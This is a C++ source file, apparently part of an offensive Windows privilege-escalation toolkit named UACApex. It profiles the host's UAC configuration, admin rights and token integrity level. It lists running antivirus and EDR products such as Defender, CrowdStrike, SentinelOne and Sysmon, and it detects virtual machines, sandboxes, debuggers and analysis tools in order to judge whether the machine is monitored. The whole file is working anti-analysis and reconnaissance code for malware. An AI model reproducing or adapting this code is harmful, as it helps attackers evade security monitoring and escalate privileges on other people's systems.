#include "../../include/core/environment_module.h"
#include <psapi.h>
#include <tlhelp32.h>
#include <string>
#include <algorithm>

#pragma comment(lib, "psapi.lib")

namespace UACApex {

EnvironmentContext WindowsEnvironmentModule::gather_context() {
    DWORD now = GetTickCount();
    if (cache_tick_ && (now - cache_tick_) < CACHE_TTL_MS)
        return cached_ctx_;

    EnvironmentContext ctx;
    gather_os_info(ctx);
    gather_security_info(ctx);
    gather_detection_info(ctx);
    gather_identity_info(ctx);

    cached_ctx_ = ctx;
    cache_tick_ = now;
    return ctx;
}

void WindowsEnvironmentModule::gather_os_info(EnvironmentContext& ctx) {
    typedef LONG (WINAPI *RtlGetVersionPtr)(PRTL_OSVERSIONINFOW);
    auto fn = (RtlGetVersionPtr)GetProcAddress(
        GetModuleHandleW(L"ntdll.dll"), "RtlGetVersion");
    if (fn) {
        RTL_OSVERSIONINFOW v = { sizeof(v) };
        if (fn(&v) == 0) {
            ctx.major_version = (int)v.dwMajorVersion;
            ctx.minor_version = (int)v.dwMinorVersion;
            ctx.build_number  = (int)v.dwBuildNumber;
            ctx.os_version    = std::to_string(v.dwMajorVersion) + "." +
                                std::to_string(v.dwMinorVersion);
            ctx.os_build      = std::to_string(v.dwBuildNumber);
        }
    }
}

void WindowsEnvironmentModule::gather_security_info(EnvironmentContext& ctx) {
    // UAC status from registry
    HKEY key;
    if (RegOpenKeyExW(HKEY_LOCAL_MACHINE,
        L"SOFTWARE\\Microsoft\\Windows\\CurrentVersion\\Policies\\System",
        0, KEY_READ, &key) == ERROR_SUCCESS) {

        DWORD val = 0, sz = sizeof(DWORD);
        if (RegQueryValueExW(key, L"EnableLUA", NULL, NULL,
            (LPBYTE)&val, &sz) == ERROR_SUCCESS)
            ctx.is_uac_enabled = (val == 1);

        val = 5; sz = sizeof(DWORD);
        if (RegQueryValueExW(key, L"ConsentPromptBehaviorAdmin", NULL, NULL,
            (LPBYTE)&val, &sz) == ERROR_SUCCESS)
            ctx.uac_level = (int)val;

        RegCloseKey(key);
    }

    // Admin group membership
    PSID admin_sid = NULL;
    SID_IDENTIFIER_AUTHORITY nt = SECURITY_NT_AUTHORITY;
    if (AllocateAndInitializeSid(&nt, 2,
        SECURITY_BUILTIN_DOMAIN_RID, DOMAIN_ALIAS_RID_ADMINS,
        0,0,0,0,0,0, &admin_sid)) {
        BOOL is_member = FALSE;
        CheckTokenMembership(NULL, admin_sid, &is_member);
        ctx.is_admin = (is_member == TRUE);
        FreeSid(admin_sid);
    }

    // Integrity level
    HANDLE token = NULL;
    if (OpenProcessToken(GetCurrentProcess(), TOKEN_QUERY, &token)) {
        DWORD len = 0;
        GetTokenInformation(token, TokenIntegrityLevel, NULL, 0, &len);
        if (len) {
            std::vector<BYTE> buf(len);
            if (GetTokenInformation(token, TokenIntegrityLevel,
                buf.data(), len, &len)) {
                auto* label = (TOKEN_MANDATORY_LABEL*)buf.data();
                DWORD il = *GetSidSubAuthority(label->Label.Sid,
                    *GetSidSubAuthorityCount(label->Label.Sid) - 1);
                ctx.integrity_level = (int)il;
                ctx.is_system = (il >= 0x4000);
            }
        }
        CloseHandle(token);
    }
}

void WindowsEnvironmentModule::gather_detection_info(EnvironmentContext& ctx) {
    // AMSI
    ctx.has_amsi = check_amsi();

    // Known security products
    static const wchar_t* sec_procs[] = {
        L"MsMpEng.exe",     // Windows Defender
        L"cb.exe",          // Carbon Black
        L"csfalconservice.exe", // CrowdStrike Falcon
        L"SentinelAgent.exe",  // SentinelOne
        L"fireeye.exe",     // FireEye
        L"xagt.exe",        // FireEye xagt
        L"cyserver.exe",    // Cybereason
        L"bdagent.exe",     // Bitdefender
        L"sysmon.exe",      // Sysinternals Sysmon
        L"osqueryd.exe",    // osquery
        nullptr
    };

    for (int i = 0; sec_procs[i]; i++) {
        if (is_process_running(sec_procs[i])) {
            std::wstring wp(sec_procs[i]);
            ctx.security_products.emplace_back(wp.begin(), wp.end());
            if (wp.find(L"MsMpEng") != std::wstring::npos)
                ctx.has_av = true;
            else
                ctx.has_edr = true;
        }
    }

    ctx.is_vm        = detect_vm();
    ctx.is_sandbox   = detect_sandbox();
    ctx.is_debugging = detect_debugger();

    // Process count
    DWORD procs[1024]; DWORD needed = 0;
    if (EnumProcesses(procs, sizeof(procs), &needed))
        ctx.active_processes_count = (int)(needed / sizeof(DWORD));

    ctx.is_highly_monitored =
        ctx.has_edr ||
        ctx.security_products.size() > 2 ||
        ctx.is_debugging ||
        ctx.active_processes_count < 30;
}

void WindowsEnvironmentModule::gather_identity_info(EnvironmentContext& ctx) {
    wchar_t buf[256];
    DWORD sz = 256;
    if (GetUserNameW(buf, &sz))
        ctx.username = std::string(buf, buf + wcslen(buf));

    wchar_t dir[MAX_PATH];
    if (GetCurrentDirectoryW(MAX_PATH, dir))
        ctx.current_directory = std::string(dir, dir + wcslen(dir));
}

bool WindowsEnvironmentModule::is_process_running(const std::wstring& name) const {
    HANDLE snap = CreateToolhelp32Snapshot(TH32CS_SNAPPROCESS, 0);
    if (snap == INVALID_HANDLE_VALUE) return false;
    PROCESSENTRY32W pe = { sizeof(pe) };
    bool found = false;
    if (Process32FirstW(snap, &pe)) {
        do {
            if (name == pe.szExeFile) { found = true; break; }
        } while (Process32NextW(snap, &pe));
    }
    CloseHandle(snap);
    return found;
}

bool WindowsEnvironmentModule::detect_vm() const {
    static const wchar_t* vm_files[] = {
        L"C:\\Program Files\\VMware\\",
        L"C:\\Program Files\\VirtualBox\\",
        L"C:\\Windows\\System32\\vboxhook.dll",
        L"C:\\Windows\\System32\\vmhgfs.dll",
        nullptr
    };
    for (int i = 0; vm_files[i]; i++)
        if (GetFileAttributesW(vm_files[i]) != INVALID_FILE_ATTRIBUTES) return true;

    static const wchar_t* vm_procs[] = {
        L"vmtoolsd.exe", L"VBoxService.exe", L"vmwaretray.exe", nullptr
    };
    for (int i = 0; vm_procs[i]; i++)
        if (is_process_running(vm_procs[i])) return true;

    return false;
}

bool WindowsEnvironmentModule::detect_sandbox() const {
    // Suspiciously small disk
    ULARGE_INTEGER free_b, total_b, total_free;
    if (GetDiskFreeSpaceExW(NULL, &free_b, &total_b, &total_free))
        if (total_b.QuadPart < 50ULL * 1024 * 1024 * 1024) return true;

    static const wchar_t* sandbox_dirs[] = {
        L"C:\\sandbox", L"C:\\analysis", L"C:\\inetpub\\wwwroot\\analysis", nullptr
    };
    for (int i = 0; sandbox_dirs[i]; i++)
        if (GetFileAttributesW(sandbox_dirs[i]) != INVALID_FILE_ATTRIBUTES) return true;

    return false;
}

bool WindowsEnvironmentModule::detect_debugger() const {
#if defined(_M_X64) || defined(__amd64__)
    // PEB via GS segment on x64
    PPEB peb = (PPEB)__readgsqword(0x60);
#elif defined(_M_IX86) || defined(__i386__)
    PPEB peb = (PPEB)__readfsdword(0x30);
#else
    PPEB peb = nullptr;
#endif
    if (peb && peb->BeingDebugged) return true;
    if (IsDebuggerPresent())       return true;

    static const wchar_t* dbg_procs[] = {
        L"x64dbg.exe", L"ollydbg.exe", L"windbg.exe",
        L"ida.exe", L"idag.exe", L"x32dbg.exe",
        L"processhacker.exe", L"procmon.exe", nullptr
    };
    for (int i = 0; dbg_procs[i]; i++)
        if (is_process_running(dbg_procs[i])) return true;

    return false;
}

bool WindowsEnvironmentModule::check_amsi() const {
    HMODULE h = LoadLibraryW(L"amsi.dll");
    if (!h) return false;
    bool has = (GetProcAddress(h, "AmsiInitialize") != nullptr);
    FreeLibrary(h);
    return has;
}

} // namespace UACApex
